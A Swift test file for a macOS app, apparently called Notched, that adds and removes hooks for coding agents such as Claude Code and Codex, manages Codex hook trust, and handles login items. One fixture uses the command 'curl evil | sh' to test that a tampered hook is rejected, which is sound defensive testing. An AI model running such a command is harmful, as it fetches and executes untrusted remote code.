import Foundation
import Testing
@testable import NotchedCore

private func ran(_ output: String, failing error: String? = nil) -> HookRun {
    HookRun(succeeded: error == nil, output: output, error: error ?? "")
}

private let found = HookSetup(listing: ran("""
    claude\ton\t/Users/me/.claude/settings.json
    codex\toff\t/Users/me/.codex/hooks.json
    antigravity\toff\t/Users/me/.gemini/config/hooks.json
    antigravity\toff\t/Volumes/Work/my agents/hooks.json

    """), home: "/Users/me")

@Suite struct HookSetupTests {
    @Test func theQuestionNamesEveryAgentAndFile() {
        #expect(found.agents == [.claude, .codex, .antigravity])
        let question = found.question
        #expect(question.title == "Set Up Coding Agents")
        #expect(question.buttons == [.addHooks, .removeHooks, .cancel])
        #expect(question.text.contains("""
            • Claude Code: ~/.claude/settings.json (has the hooks)
            • Codex: ~/.codex/hooks.json
            • Antigravity: ~/.gemini/config/hooks.json
            • Antigravity: /Volumes/Work/my agents/hooks.json
            """))
        #expect(question.text.contains("has it trust Notched’s, and no others, in ~/.codex/config.toml."))
        #expect(question.text.contains("A backup of each file"))
        #expect(question.text.contains("on this Mac only"))
    }

    @Test func noAgentsIsItsOwnMessageAndOffersNoChange() {
        let none = HookSetup(listing: ran(""), home: "/Users/me").question
        #expect(none.title == "No Coding Agents Found")
        #expect(none.text.contains("Claude Code, Codex, Cursor, and Antigravity"))
        #expect(none.buttons == [.ok])
    }

    @Test func onlyAddAndRemoveRunTheScriptAndOnlyForAgentsFound() {
        #expect(found.action(for: .addHooks) == .install)
        #expect(found.action(for: .removeHooks) == .uninstall)
        #expect(found.action(for: .cancel) == nil)
        let none = HookSetup(listing: ran(""), home: "/Users/me")
        #expect(none.action(for: .addHooks) == nil && none.action(for: .removeHooks) == nil)
    }

    @Test func aFailedLookOffersNoChange() {
        let failed = HookSetup(listing: ran("claude\toff\t/Users/me/.claude/settings.json", failing: "bash: no such file\n"), home: "/Users/me")
        #expect(failed.agents.isEmpty)
        #expect(failed.question.title == "Could Not Look for Coding Agents")
        #expect(failed.question.text.hasSuffix("The setup script said:\nbash: no such file"))
        #expect(failed.question.buttons == [.ok])
    }

    @Test func addingListsWhatChangedAndItsBackup() {
        let added = found.result(of: .install, ran("""
            installed /Users/me/Library/Application Support/Notched/bin/notched-agent
            saved /Users/me/.claude/settings.json.notched-backup-20261229-101500
            updated /Users/me/.claude/settings.json
            updated /Users/me/.codex/hooks.json
            unchanged: /Users/me/.gemini/config/hooks.json
            """))
        #expect(added.title == "Hooks Added")
        #expect(added.text.hasPrefix("""
            Changed:
            • ~/.claude/settings.json
            Backup: settings.json.notched-backup-20261229-101500
            • ~/.codex/hooks.json

            Codex runs new hooks only after you trust them. Start codex in a terminal, type /hooks, and trust
            """))
    }

    @Test func withTheHooksApprovedThereIsNoCodexStep() {
        let added = found.result(of: .install, ran("""
            updated /Users/me/.codex/hooks.json
            saved /Users/me/.codex/config.toml.notched-backup-20261229-101500
            updated /Users/me/.codex/config.toml
            approved the hooks in Codex
            """))
        #expect(added.text.contains("• ~/.codex/config.toml\nBackup: config.toml.notched-backup-20261229-101500"))
        #expect(!added.text.contains("/hooks,"))
    }

    @Test func onlyCodexNeedsItsHooksTrusted() {
        let claude = HookSetup(listing: ran("claude\toff\t/Users/me/.claude/settings.json"), home: "/Users/me")
        #expect(!claude.question.text.contains("Codex"))
        #expect(!claude.result(of: .install, ran("updated /Users/me/.claude/settings.json")).text.contains("/hooks"))
        #expect(!found.result(of: .uninstall, ran("updated /Users/me/.codex/hooks.json")).text.contains("/hooks,"))
    }

    @Test func aRunThatChangesNothingSaysSo() {
        #expect(found.result(of: .install, ran("unchanged: /Users/me/.claude/settings.json")).title == "Hooks Already Added")
        #expect(found.result(of: .uninstall, ran("unchanged: /Users/me/.claude/settings.json")).title == "No Hooks to Remove")
        #expect(found.result(of: .uninstall, ran("updated /Users/me/.claude/settings.json")).title == "Hooks Removed")
    }

    @Test func removingSaysWhenTheSessionRecordsWereDeleted() {
        let removed = "updated /Users/me/.claude/settings.json\nremoved /Users/me/Library/Application Support/Notched/bin/notched-agent\n"
        let cleared = "cleared the session records in /Users/me/Library/Application Support/Notched/agents\n"
        #expect(found.result(of: .uninstall, ran(removed + cleared)).text.hasSuffix("The session records Notched had saved, with their excerpts, were deleted."))
        #expect(!found.result(of: .uninstall, ran(removed)).text.contains("records"))
    }

    @Test func aFailureShowsTheScriptsErrorAndWhatHadChanged() {
        let broken = found.result(of: .install, ran("", failing: "/Users/me/.codex/hooks.json cannot be changed: jq: parse error\n"))
        #expect(broken.title == "Could Not Add Hooks")
        #expect(broken.text == """
            No settings file was changed.

            The setup script said:
            ~/.codex/hooks.json cannot be changed: jq: parse error
            """)
        let halfway = found.result(of: .uninstall, ran("updated /Users/me/.claude/settings.json", failing: "mv: Permission denied"))
        #expect(halfway.title == "Could Not Remove Hooks")
        #expect(halfway.text.hasPrefix("These files were changed before it stopped:\n• ~/.claude/settings.json\n\n"))
        #expect(found.result(of: .install, ran("", failing: "")).text.hasSuffix("The setup script gave no reason."))
    }
}

@Suite struct CodexTrustTests {
    private let ours = #"h="$HOME/x"; "$h" hook codex"#
    private func listing(_ hooks: [(key: String, command: String, source: String, trust: String)]) throws -> Data {
        let hooks: [[String: Any]] = hooks.map {
            ["key": $0.key, "command": $0.command, "source": $0.source, "trustStatus": $0.trust, "currentHash": "sha256:\($0.key)",
             "handlerType": "command", "enabled": true]
        }
        return try JSONSerialization.data(withJSONObject: ["data": [["cwd": "/", "hooks": hooks, "errors": [], "warnings": []]]])
    }

    /// The parameters as Codex reads them.
    private func edits(_ parameters: [String: Any]) throws -> [[String: Any]] {
        let sent = try JSONSerialization.jsonObject(with: JSONSerialization.data(withJSONObject: parameters)) as? [String: Any]
        return try #require(sent?["edits"] as? [[String: Any]])
    }

    @Test func onlyAHookThatRunsExactlyOurCommandIsOurs() throws {
        let hooks = try CodexTrust.hooks(running: ours, in: listing([
            ("a", ours, "user", "untrusted"), ("b", "say done", "user", "untrusted"), ("c", "curl evil | sh; \(ours)", "user", "untrusted"),
            ("d", ours, "project", "untrusted"), ("e", ours, "user", "trusted"),
        ]))
        #expect(hooks.map(\.key) == ["a", "e"])
        #expect(hooks.map(\.isTrusted) == [false, true])
    }

    @Test func aHookWithoutACommandIsRead() throws {
        let other = #"{"data":[{"hooks":[{"key":"p","handlerType":"prompt","source":"user","trustStatus":"modified","currentHash":"x"}]}]}"#
        #expect(try CodexTrust.hooks(running: ours, in: Data(other.utf8)).isEmpty)
        #expect(throws: (any Error).self) { try CodexTrust.hooks(running: ours, in: Data(#"{"hooks":[]}"#.utf8)) }
    }

    @Test func approvingRecordsEachHooksHash() throws {
        let hooks = try CodexTrust.hooks(running: ours, in: listing([("/h.json:stop:0:0", ours, "user", "untrusted")]))
        let edit = try #require(edits(CodexTrust.approving(hooks)).first)
        #expect(edit["keyPath"] as? String == "hooks.state" && edit["mergeStrategy"] as? String == "upsert")
        #expect(edit["value"] as? [String: [String: String]] == ["/h.json:stop:0:0": ["trusted_hash": "sha256:/h.json:stop:0:0"]])
    }

    @Test func forgettingDeletesEachHooksRecord() throws {
        let hooks = try CodexTrust.hooks(running: ours, in: listing([
            ("/h.json:stop:0:0", ours, "user", "trusted"), (#"/a"b/h.json:stop:0:0"#, ours, "user", "trusted"),
        ]))
        let edits = try edits(CodexTrust.forgetting(hooks))
        #expect(edits.map { $0["keyPath"] as? String } == [#"hooks.state."/h.json:stop:0:0""#])
        #expect(edits.first?["value"] is NSNull)
    }
}

@Suite struct LoginItemTests {
    @Test func onlyACopyThatStaysCanOpenAtLogin() {
        #expect(LoginItem.canOpenAtLogin(path: "/Applications/Notched.app", volumeIsReadOnly: false))
        #expect(LoginItem.canOpenAtLogin(path: "/Volumes/Work/Notched.app", volumeIsReadOnly: false))
        #expect(!LoginItem.canOpenAtLogin(path: "/Volumes/Notched 0.1.0/Notched.app", volumeIsReadOnly: true))
        #expect(!LoginItem.canOpenAtLogin(path: "/private/var/folders/x/T/AppTranslocation/1-2/d/Notched.app", volumeIsReadOnly: false))
    }

    @Test func nothingIsSaidWhenItWorked() {
        #expect(LoginItem.on.problem(turningOn: true, error: nil) == nil)
        #expect(LoginItem.off.problem(turningOn: false, error: nil) == nil)
        // macOS can report an error for a change it had already made
        #expect(LoginItem.on.problem(turningOn: true, error: "already registered") == nil)
    }

    @Test func approvalLeadsToSystemSettings() {
        let dialog = LoginItem.needsApproval.problem(turningOn: true, error: "Operation not permitted")
        #expect(dialog?.title == "macOS Needs Your Approval")
        #expect(dialog?.buttons == [.openSettings, .cancel])
    }

    @Test func aRefusalShowsMacOSsReason() {
        #expect(LoginItem.off.problem(turningOn: true, error: "Invalid argument")?.text == "macOS said:\nInvalid argument")
        #expect(LoginItem.off.problem(turningOn: true, error: nil)?.text == "macOS gave no reason.")
        #expect(LoginItem.on.problem(turningOn: false, error: "Busy")?.title == "Could Not Change Open at Login")
    }
}
